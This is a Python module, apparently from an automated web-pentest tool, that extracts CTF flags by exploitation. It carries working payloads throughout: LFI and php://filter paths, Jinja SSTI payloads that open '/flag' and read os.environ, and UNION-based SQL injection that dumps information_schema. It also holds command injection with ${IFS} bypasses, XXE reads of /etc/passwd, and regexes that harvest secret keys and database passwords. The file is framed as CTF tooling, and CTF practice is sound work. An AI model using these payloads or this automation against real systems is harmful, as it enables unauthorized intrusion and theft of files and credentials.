#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTF 专属受控只读提取器与旗标审计模块（仅在 profile=='ctf' / mode=='ctf_extract' 下激活）。"""
from __future__ import annotations

import html
import json
import os
import re

try:
    from . import contracts, state
except ImportError:
    import contracts  # type: ignore[no-redef]
    import state  # type: ignore[no-redef]

import evidence_assert  # noqa: E402

LFI_FILTER_PREFIX = "php://filter/convert.base64-encode/resource="
LFI_CTF_PAYLOADS = (
    "/flag", "../../../../flag", "/flag.txt", "../../../../flag.txt", "/app/flag", "/app/flag.txt",
    LFI_FILTER_PREFIX + "/flag", LFI_FILTER_PREFIX + "flag.php", LFI_FILTER_PREFIX + "index.php",
)
SSTI_CTF_PAYLOADS = (
    "{{config.items()}}", "{{cycler.__init__.__globals__.os.environ}}",
    "{{cycler.__init__.__globals__.__builtins__.open('/flag').read()}}",
    "{{request.application.__globals__.__builtins__.open('/flag').read()}}",
)
SQLI_CLOSE_PAIRS = (
    ("'", "-- -"), ("'", "#"), ('"', "-- -"), ('"', "#"),
    ("')", "-- -"), ("')", "#"), ('")', "-- -"), ('")', "#"), ("1", "-- -"), ("1", "#"),
)
SQLI_META_QUERIES = (
    ("sqlite", "(SELECT group_concat(name || ':' || sql, ' | ') FROM sqlite_master WHERE type='table')"),
    ("mysql", "(SELECT GROUP_CONCAT(CONCAT(table_name, ':', column_name) SEPARATOR ' | ') FROM information_schema.columns WHERE table_schema=DATABASE())"),
    ("pgsql", "(SELECT string_agg(table_name || ':' || column_name, ' | ') FROM information_schema.columns WHERE table_schema=current_schema())"),
)
_SQL_KEYWORDS = frozenset({"primary", "foreign", "unique", "check", "constraint", "key", "create", "table", "select", "from", "where", "index", "default", "null", "not"})
_CMDI_SEPARATORS = (";", "|", "||", "&&", "\n")
_L0_SCRIPT_EXT_RE = re.compile(r"\.(?:php\d?|phtml|phar|py|rb|pl|sh|jsp|aspx?|cgi)\Z", re.I)
_FILE_EXT_PAT = r"\.(?:php\d?|phtml|phar|inc|py|rb|pl|txt|json|ya?ml|conf|cfg|ini)"
_INCLUDE_PATH_RE = re.compile(rf"(?:include(?:_once)?|require(?:_once)?|file_get_contents|readfile|fopen)\s*\(?\s*['\"]([^'\"\r\n]{{1,120}}{_FILE_EXT_PAT})['\"]", re.I)
_GENERIC_FILE_PATH_RE = re.compile(rf"['\"]([A-Za-z0-9_./-]{{1,120}}{_FILE_EXT_PAT})['\"]", re.I)
_SOURCE_PARAM_CLUE_RE = re.compile(
    r"""(?:\$_(?:GET|POST|REQUEST)\s*\[\s*['"]([A-Za-z0-9_.-]{1,40})['"]\s*\]|"""
    r"""request\.(?:args|form|values|json)\.get\(\s*['"]([A-Za-z0-9_.-]{1,40})['"]|"""
    r"""\breq\.(?:query|body)\.([A-Za-z0-9_]{1,40})\b)"""
)
_SECRET_ASSIGN_RE = re.compile(
    r"""(?P<name>(?:SECRET_KEY|JWT_SECRET|APP_SECRET|SIGNING_KEY|DB_PASSWORD|DB_PASS|"""
    r"""DB_USER|DB_DSN|DATABASE_URL|MYSQL_PASSWORD|POSTGRES_PASSWORD|API_KEY|ACCESS_KEY)[A-Z0-9_]*)"""
    r"""\s*[:=]\s*['"](?P<value>[^'"\r\n]{4,128})['"]""", re.I,
)
_STYLE_SCRIPT_BLOCK_RE = re.compile(r"<(?:style|script)\b[^>]*>.*?</(?:style|script)>", re.I | re.S)
_URI_SCHEME_PREFIXES = frozenset({"http", "https", "data", "mailto", "javascript", "blob", "about", "tel", "urn", "ws", "wss"})
_SQL_IDENT_RE = re.compile(r"[A-Za-z_][A-Za-z0-9_]{0,40}")
_SQL_PAIR_RE = re.compile(r"\b([A-Za-z_][A-Za-z0-9_]{0,40})\s*:\s*([A-Za-z_][A-Za-z0-9_]{0,40})\b")
_TIER0_COL_RE = re.compile(r"(?:flag|secret|token|pass|pwd|cred|key|priv)", re.I)
_TIER1_COL_RE = re.compile(r"(?:auth|session|config|admin|note|content|message|data|value|text)", re.I)


def extract_file_clues(text: str) -> list[str]:
    if not isinstance(text, str) or not text:
        return []
    out, seen = [], set()
    for rx in (_INCLUDE_PATH_RE, _GENERIC_FILE_PATH_RE):
        for m in rx.finditer(text):
            raw = str(m.group(1) or "").strip().replace("\\", "/")
            if raw and len(raw) <= 120 and not raw.lower().startswith(("http://", "https://")) and raw not in seen:
                seen.add(raw)
                out.append(raw)
                if len(out) >= 12:
                    return out
    return out


def extract_ctf_text_clues(txt: str) -> tuple[list[str], list[str], list[tuple[str, str]]]:
    if not isinstance(txt, str) or not txt:
        return [], [], []
    params = list(dict.fromkeys(p for cm in _SOURCE_PARAM_CLUE_RE.finditer(txt) if (p := next((g.strip() for g in cm.groups() if g and g.strip()), ""))))
    secrets = list(dict.fromkeys((n, v) for sm in _SECRET_ASSIGN_RE.finditer(txt) if (n := str(sm.group("name") or "").strip()) and (v := str(sm.group("value") or "").strip())))
    return params, extract_file_clues(txt), secrets


def _wm_known_paths(rundir: str | None, task: dict) -> list[str]:
    if not rundir or not isinstance(task, dict):
        return []
    try:
        wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
        return [str(p).strip() for p in (wm.get("known_paths") or ()) if isinstance(p, str) and str(p).strip()] if isinstance(wm, dict) else []
    except Exception:                                             # noqa: BLE001
        return []


def same_origin_l0_script_targets(task: dict, rundir: str | None) -> list[str]:
    if not rundir or not isinstance(task, dict):
        return []
    endpoint = str(task.get("endpoint") or "")
    origin = contracts.url_origin(endpoint)
    if not origin:
        return []
    try:
        rows = state.read(rundir, "l0")
    except Exception:                                             # noqa: BLE001
        return []
    if not isinstance(rows, list):
        return []
    base_parts = [x for x in (contracts.url_path(endpoint).rsplit("/", 1)[0] or "/").strip("/").split("/") if x]
    out, seen, primary = [], set(), []

    def _add(path_s: str, *, is_primary: bool = False) -> None:
        p = re.sub(r"^(?:\./)+", "", str(path_s or "").strip().replace("\\", "/")).lstrip("/")
        parts = [x for x in p.split("/") if x not in ("", ".")] if (p and len(p) <= 120) else []
        if parts and p.count("..") <= 2:
            norm = "/".join(parts)
            if norm not in seen:
                seen.add(norm)
                out.append(norm)
                if is_primary:
                    primary.append(norm)

    for row in rows:
        if not isinstance(row, dict):
            continue
        url = str(row.get("url") or row.get("endpoint") or "").strip()
        path = contracts.url_path(url).lstrip("/") if (url and contracts.url_origin(url) == origin) else ""
        if not path or not _L0_SCRIPT_EXT_RE.search(path):
            continue
        t_parts = [x for x in path.strip("/").split("/") if x]
        i = 0
        while i < len(t_parts) and i < len(base_parts) and t_parts[i] == base_parts[i]:
            i += 1
        rel = "/".join([".."] * (len(base_parts) - i) + t_parts[i:])
        for cand in (path.rsplit("/", 1)[-1], path, rel):
            if cand:
                _add(cand, is_primary=True)
    for prefix in ("../", "../../"):
        for p in primary:
            if not p.startswith(".."):
                _add(prefix + p)
    return out[:16]


def lfi_ctf_payloads(task: dict, rundir: str | None) -> list[str]:
    cands = [LFI_FILTER_PREFIX + t for t in same_origin_l0_script_targets(task, rundir)] + list(LFI_CTF_PAYLOADS)
    return list(dict.fromkeys(pl for pl in cands if isinstance(pl, str) and pl))[:20]


def lfi_relative_dir_prefix(payload: str) -> str:
    s = str(payload or "").strip()
    if s.startswith("php://"):
        idx = s.find("resource=")
        s = s[idx + 9:] if idx >= 0 else ""
    m = re.match(r"^((?:\.\./|\./)+)", s)
    return m.group(1) if m else ""


def lfi_enqueue_ctf_followups(payload: str, clue_paths, *, seen_values: set[str], queued_values: set[str], queue: list[tuple[str, int]], followups: int, max_followups: int = 4) -> int:
    rel_prefix = lfi_relative_dir_prefix(payload)
    for path in clue_paths or ():
        target = str(path or "").strip()
        if not target:
            continue
        cands = [target] + ([rel_prefix + target] if (rel_prefix and not target.startswith(("/", "./", "../", "php://", "file://"))) else [])
        for cand in cands:
            follow_pl = cand if cand.startswith("php://") else (LFI_FILTER_PREFIX + cand)
            if follow_pl not in seen_values and follow_pl not in queued_values:
                queued_values.add(follow_pl)
                queue.append((follow_pl, 1))
                followups += 1
                if followups >= max_followups:
                    return followups
    return followups


def probe_has_ctf_flag(probe: dict, runtime: dict) -> bool:
    body = str((probe if isinstance(probe, dict) else {}).get("body") or "")
    return bool(body and evidence_assert.detect_ctf_flag(body, profile="ctf", flag_regex=(runtime if isinstance(runtime, dict) else {}).get("flag_regex")))


def _strip_html_noise_blocks(raw: str) -> str:
    return _STYLE_SCRIPT_BLOCK_RE.sub(" ", html.unescape(raw)) if isinstance(raw, str) and raw else ""


def sql_metadata_candidates(body: str, *, max_tables: int = 5, baseline_body: str = "") -> list[tuple[str, str]]:
    if not isinstance(body, str) or not body:
        return []
    text = _strip_html_noise_blocks(body)
    base_pairs = {(bm.group(1).lower(), bm.group(2).lower()) for bm in _SQL_PAIR_RE.finditer(_strip_html_noise_blocks(baseline_body))} if isinstance(baseline_body, str) and baseline_body else set()
    table_cols: dict[str, list[str]] = {}

    def _add(table, col, *, from_ddl: bool = False) -> None:
        t, c = str(table or "").strip(), str(col or "").strip()
        if not (_SQL_IDENT_RE.fullmatch(t) and _SQL_IDENT_RE.fullmatch(c)):
            return
        tl, cl = t.lower(), c.lower()
        if tl in _SQL_KEYWORDS or cl in _SQL_KEYWORDS or (not from_ddl and (tl in _URI_SCHEME_PREFIXES or (tl, cl) in base_pairs)):
            return
        cols = table_cols.setdefault(t, [])
        if c not in cols:
            cols.append(c)

    for m in _SQL_PAIR_RE.finditer(text):
        _add(m.group(1), m.group(2))
    for m in re.finditer(r"CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?[`\"\[]?([A-Za-z_][A-Za-z0-9_]*)[`\"\]]?\s*\(", text, re.I):
        table, start, depth, end = m.group(1), m.end() - 1, 0, None
        for idx in range(start, min(len(text), start + 4000)):
            depth += (1 if text[idx] == "(" else (-1 if text[idx] == ")" else 0))
            if depth == 0:
                end = idx
                break
        if end is None:
            continue
        parts, cur, d = [], [], 0
        for ch in text[start + 1:end]:
            d = d + 1 if ch == "(" else (max(0, d - 1) if ch == ")" else d)
            if ch == "," and d == 0:
                parts.append("".join(cur))
                cur = []
            else:
                cur.append(ch)
        for part in parts + (["".join(cur)] if cur else []):
            if m2 := re.match(r"""[`"\[]?([A-Za-z_][A-Za-z0-9_]*)[`"\]]?\s+""", part.strip()):
                _add(table, m2.group(1), from_ddl=True)
    if not table_cols:
        return []
    scored = sorted(
        (0 if _TIER0_COL_RE.search(col) else (1 if _TIER1_COL_RE.search(col) else (2 if (_TIER0_COL_RE.search(t) or _TIER1_COL_RE.search(t)) else 3)), idx, t, col)
        for idx, (t, col) in enumerate((tb, cl) for tb, cls in table_cols.items() for cl in cls)
    )
    out, tables, per_table = [], [], {}
    for _, _, table, col in scored:
        if table not in tables:
            if len(tables) >= max_tables:
                continue
            tables.append(table)
        if per_table.get(table, 0) < 2:
            per_table[table] = per_table.get(table, 0) + 1
            out.append((table, col))
            if len(out) >= 10:
                break
    return out


def _make_budgeted_sender(budget_n: int, send_probe_fn, runtime: dict, task: dict, *, method: str, endpoint: str, param: str, source: str):
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    budget = [budget_n]

    def _send(value: str, phase: str):
        if budget[0] <= 0:
            return None
        budget[0] -= 1
        return send_probe_fn(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=value, source=source, phase=phase)

    return budget, _send


def sqli_union_extract(task: dict, runtime: dict, mode: str, *, endpoint: str, method: str, param: str, base_probe: dict | None, attempts_out: list[dict] | None, send_probe_fn, assess_and_commit_fn, load_confirmed_vector_fn, is_sqli_error_fn, scrub_sqli_echo_fn) -> dict | None:
    if mode != "ctf_extract":
        return None
    rundir = runtime.get("rundir")
    budget, _send = _make_budgeted_sender(28, send_probe_fn, runtime, task, method=method, endpoint=endpoint, param=param, source="deep_verify:sqli_union")
    close_pairs = list(SQLI_CLOSE_PAIRS)
    cvec = load_confirmed_vector_fn(task, rundir, expected_attack="sqli")
    cv_pref, cv_suff = cvec.get("close_prefix"), cvec.get("close_suffix")
    if isinstance(cv_pref, str) and cv_pref:
        pref = [cp for cp in close_pairs if cp[0] == cv_pref and (not cv_suff or cp[1] == cv_suff)] + [cp for cp in close_pairs if cp[0] == cv_pref]
        close_pairs = list(dict.fromkeys(pref + close_pairs))

    pair = fallback_pair = None
    for prefix, suffix in close_pairs:
        if budget[0] <= 0:
            break
        pr = _send(f"{prefix} OR 1=1{suffix}", "union_closure")
        if pr is None or is_sqli_error_fn(pr):
            continue
        fallback_pair = fallback_pair or (prefix, suffix)
        if not isinstance(base_probe, dict) or pr.get("status") != base_probe.get("status") or pr.get("body") != base_probe.get("body"):
            pair = (prefix, suffix)
            break
    pair = pair or fallback_pair
    if pair is None:
        return None
    prefix, suffix = pair
    noise_body = str((base_probe if isinstance(base_probe, dict) else {}).get("body") or "")

    def _usel(cols: list[str], tail: str = "") -> str:
        return f"{prefix} UNION SELECT {','.join(cols)}{tail}{suffix}"

    n = chosen_pr = None
    for cand_n in range(1, 9):
        if budget[0] <= 0:
            break
        pr = _send(_usel(["NULL"] * cand_n), "union_columns")
        if pr is not None and not is_sqli_error_fn(pr):
            n, chosen_pr = cand_n, pr
            break
    if n is None:
        return None
    noise_body = noise_body or str((chosen_pr or {}).get("body") or "")

    k, markers = None, [f"parallax_col_{idx}" for idx in range(1, n + 1)]
    val = _usel([f"'{m}'" for m in markers])
    pr = _send(val, "union_echo")
    if pr is not None:
        noise_body = noise_body or str(pr.get("body") or "")
        visible = scrub_sqli_echo_fn(pr["body"], val)
        vis_cols = [idx for idx, m in enumerate(markers, 1) if m in visible]
        if vis_cols:
            k = next((idx for idx in vis_cols if idx > 1), vis_cols[0])
        else:
            for idx in range(1, n + 1):
                if budget[0] <= 0:
                    break
                val2 = _usel(["'parallax_echo_probe'" if j == idx else "NULL" for j in range(1, n + 1)])
                pr2 = _send(val2, "union_echo_col")
                if pr2 is not None and "parallax_echo_probe" in scrub_sqli_echo_fn(pr2["body"], val2):
                    k = idx
                    break
    k = k or 1

    candidates: list[tuple[str, str]] = []
    for _dialect, query in SQLI_META_QUERIES:
        if budget[0] <= 0:
            break
        pr = _send(_usel([query if j == k else "NULL" for j in range(1, n + 1)]), "union_meta")
        if pr is not None and not is_sqli_error_fn(pr) and (parsed := sql_metadata_candidates(pr["body"], baseline_body=noise_body)):
            candidates = parsed
            break
    for table, col in candidates:
        if budget[0] <= 0:
            break
        pr = _send(_usel([f"{table}.{col}" if j == k else "NULL" for j in range(1, n + 1)], f" FROM {table}"), "union_read")
        if pr is not None and probe_has_ctf_flag(pr, runtime):
            finding, _ = assess_and_commit_fn(
                task, runtime, attack="sqli", assert_kind="sqli", mode=mode, endpoint=endpoint, method=method,
                probe=pr, title=f"SQL 注入（通用元数据提取）：{endpoint} 参数 {param}",
                source_tag="sqli_union", param=param, attempts_out=attempts_out,
            )
            if finding is not None:
                return finding
    return None


def ssti_ctf_extract(task: dict, runtime: dict, mode: str, *, endpoint: str, method: str, param: str, best_safe_finding: dict | None, attempts_out: list[dict] | None, send_probe_fn, update_wm_clues_fn, assess_and_commit_fn, is_goal_satisfied_fn) -> tuple[dict | None, bool]:
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    best = best_safe_finding
    for pl in SSTI_CTF_PAYLOADS:
        probe = send_probe_fn(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=pl, source="deep_verify:ssti_ctf", phase="ctf_extract")
        if probe is None:
            continue
        update_wm_clues_fn(rundir, task, body_text=probe["body"], mode=mode)
        finding, _ = assess_and_commit_fn(
            task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
            probe=probe, title=f"SSTI（CTF 提取）：{endpoint} 参数 {param}", source_tag="ssti_ctf", attempts_out=attempts_out,
        )
        if finding is not None:
            if is_goal_satisfied_fn(finding, mode):
                return finding, True
            best = best or finding
    return best, False


def cmdi_target_paths(task: dict, rundir: str | None) -> list[str]:
    out: list[str] = []
    for raw in (*_wm_known_paths(rundir, task), *same_origin_l0_script_targets(task, rundir)):
        p = str(raw or "").strip().replace("\\", "/")
        if p and not p.startswith("-") and re.fullmatch(r"[A-Za-z0-9_./-]{1,80}", p) and p not in out:
            out.append(p)
            if len(out) >= 6:
                break
    return out


def cmdi_parse_listing(body: str, *, limit: int = 3) -> list[str]:
    out, seen = [], set()
    kw_re = re.compile(r"(?:flag|secret|key|token|pass|config|note|data|readme|source|app)", re.I)
    for tok in re.split(r"\s+", str(body or "")):
        t = tok.strip("[]*|,;:\"'<>()")
        if t and t not in (".", "..", "total") and not t.startswith("-") and t not in seen:
            if re.fullmatch(r"[A-Za-z0-9_.-]{1,40}", t) and (re.search(r"\.[A-Za-z0-9]{1,8}\Z", t) or kw_re.search(t)):
                seen.add(t)
                out.append(t)
                if len(out) >= limit:
                    return out
    return out


def cmdi_ctf_extract(task: dict, runtime: dict, mode: str, *, endpoint: str, method: str, param: str, working_sep: str | None, working_space: str | None, best_safe_finding: dict | None, attempts_out: list[dict] | None, send_probe_fn, cmdi_filter_hint_fn, update_wm_clues_fn, assess_and_commit_fn, is_goal_satisfied_fn) -> tuple[dict | None, bool]:
    rundir, best = runtime.get("rundir"), best_safe_finding
    seps = ([working_sep] if isinstance(working_sep, str) and working_sep else []) + [s for s in _CMDI_SEPARATORS if s != working_sep]
    spaces = ([working_space] if isinstance(working_space, str) and working_space else []) + [sp for sp in (" ", "${IFS}", "$IFS$9") if sp != working_space]
    budget, _ext_send = _make_budgeted_sender(36, send_probe_fn, runtime, task, method=method, endpoint=endpoint, param=param, source="deep_verify:cmdi_extract")
    targets = cmdi_target_paths(task, rundir)
    if not targets:
        for listing_cmd in ("ls", f"ls{spaces[0]}.."):
            for sep in seps[:3]:
                pr = _ext_send(sep + listing_cmd, "list_dir")
                if pr is not None and not cmdi_filter_hint_fn(pr) and (parsed := cmdi_parse_listing(pr["body"], limit=3)):
                    targets.extend(x for x in parsed if x not in targets)
                    break
            if targets:
                break

    tried, idx = set(), 0
    while idx < len(targets) and budget[0] > 0 and len(tried) < 8:
        target = targets[idx]
        idx += 1
        if target in tried:
            continue
        tried.add(target)
        clue_paths = []
        for sep in seps:
            executed = False
            for space in spaces:
                if budget[0] <= 0:
                    break
                pr = _ext_send(f"{sep}cat{space}{target}", "read_target")
                if pr is None:
                    continue
                if probe_has_ctf_flag(pr, runtime):
                    finding, _ = assess_and_commit_fn(
                        task, runtime, attack="cmdi", assert_kind="cmdi", mode=mode, endpoint=endpoint, method=method,
                        probe=pr, title=f"命令注入（受控只读提取）：{endpoint} 参数 {param}",
                        source_tag="cmdi_extract", param=param, attempts_out=attempts_out,
                    )
                    if finding is not None:
                        return (finding if is_goal_satisfied_fn(finding, mode) else (best or finding)), True
                st = pr.get("status")
                if not cmdi_filter_hint_fn(pr) and not (isinstance(st, int) and st >= 400) and pr.get("body"):
                    clue_paths = update_wm_clues_fn(rundir, task, body_text=pr["body"], mode=mode)
                    executed = True
                    break
            if executed:
                break
        for p in (clue_paths or ())[:2]:
            if isinstance(p, str) and p and p not in targets and len(targets) < 8:
                targets.append(p)
    return best, False


def xxe_ctf_extract(task: dict, runtime: dict, mode: str, *, endpoint: str, method: str, transports: list[tuple[str, str | None]], extract_skels: list[tuple[str, str]], best_safe_finding: dict | None, last_reason: str, attempts_out: list[dict] | None, xxe_payload_fn, send_xxe_probe_fn, decode_b64_fn, update_wm_clues_fn, assess_and_commit_fn, is_goal_satisfied_fn) -> tuple[dict | None, str, bool]:
    rundir, best = runtime.get("rundir"), best_safe_finding

    def _variants(raw_path) -> list[str]:
        p = str(raw_path or "").strip()
        if not p or len(p) > 160:
            return []
        return [p] if p.startswith(("php://", "file://")) else ([LFI_FILTER_PREFIX + p, p] + (["file://" + p] if p.startswith("/") else []))

    seeds = [c for src in (*same_origin_l0_script_targets(task, rundir), *_wm_known_paths(rundir, task)) for c in _variants(src)] + ["file:///etc/passwd"]
    init_t = list(dict.fromkeys(t for t in seeds if t))[:10]
    seen_t, queue, followups = set(init_t), [(t, 0) for t in init_t], 0
    while queue:
        target, depth = queue.pop(0)
        clue_paths: list[str] = []
        for xml in dict.fromkeys(xxe_payload_fn(target, root_tag=rt, body_template=tp) for rt, tp in extract_skels):
            for transport, field in transports:
                probe = send_xxe_probe_fn(task, runtime, xml, transport, field, source="deep_verify:xxe_ctf", phase="ctf_extract")
                if probe is None:
                    continue
                decoded = decode_b64_fn(probe["body"]) if "base64-encode" in target else []
                eval_body = (probe["body"] + "\n[base64_decoded]\n" + "\n".join(decoded))[:4096] if decoded else probe["body"]
                clue_paths.extend(p for p in (update_wm_clues_fn(rundir, task, body_text=probe["body"], mode=mode) or ()) if isinstance(p, str) and p and p not in clue_paths)
                finding, reason = assess_and_commit_fn(
                    task, runtime, attack="xxe", assert_kind="xxe", mode=mode, endpoint=endpoint, method=method,
                    probe=probe, eval_body=eval_body, commit_body=(eval_body if decoded else None),
                    title=f"XXE 受控文件读取确认：{endpoint}", source_tag="xxe_ctf", attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if is_goal_satisfied_fn(finding, mode):
                        return finding, last_reason, True
                    best = best or finding
        if depth == 0 and followups < 3:
            for path in clue_paths:
                if followups >= 3:
                    break
                added = [c for c in _variants(path) if c not in seen_t and len(seen_t) < 18 and not seen_t.add(c)]
                if added:
                    queue.extend((c, 1) for c in added)
                    followups += 1
    return best, last_reason, False


def extract_verify_script_ctf_flag(rec, *, profile: str = "blackbox", flag_regex=None):
    if str(profile or "").strip().lower() != "ctf" or not isinstance(rec, dict):
        return None, []
    rh_raw = rec.get("result_head")
    rh_obj = {}
    if isinstance(rh_raw, str) and rh_raw.strip():
        try:
            parsed = json.loads(rh_raw)
            rh_obj = parsed if isinstance(parsed, dict) else {}
        except ValueError:
            rh_obj = {}
    if rh_obj.get("blocked") is True:
        return None, []
    refs = [str(r) for r in (rh_obj.get("evidence_refs") or ()) if isinstance(r, str) and r.strip()]
    args_raw = rec.get("args")
    for idx, blob in enumerate((rh_obj.get("ctf_flag_value"), rec.get("evidence_body"), rh_obj.get("stdout"), rh_raw)):
        s = blob.strip() if (idx == 0 and isinstance(blob, str)) else (blob if isinstance(blob, str) else "")
        if s and (hit := evidence_assert.detect_ctf_flag(s, profile="ctf", flag_regex=flag_regex)):
            if not evidence_assert._request_echoes_ctf_flag(hit, request_args=args_raw):
                return hit, refs
    return None, refs


def log_contains_ctf_flag(log_path, *, profile: str = "blackbox", flag_regex=None) -> bool:
    if str(profile or "").strip().lower() != "ctf" or not log_path or not os.path.isfile(log_path):
        return False
    try:
        with open(log_path, encoding="utf-8", errors="replace") as fh:
            for raw in fh:
                if not (line := raw.strip()):
                    continue
                try:
                    rec = json.loads(line)
                except ValueError:
                    continue
                if isinstance(rec, dict) and any(
                    isinstance(v := rec.get(fld), str) and v and evidence_assert.detect_ctf_flag(v, profile="ctf", flag_regex=flag_regex)
                    for fld in ("evidence_body", "result_head", "stdout")
                ):
                    return True
    except OSError:
        return False
    return False
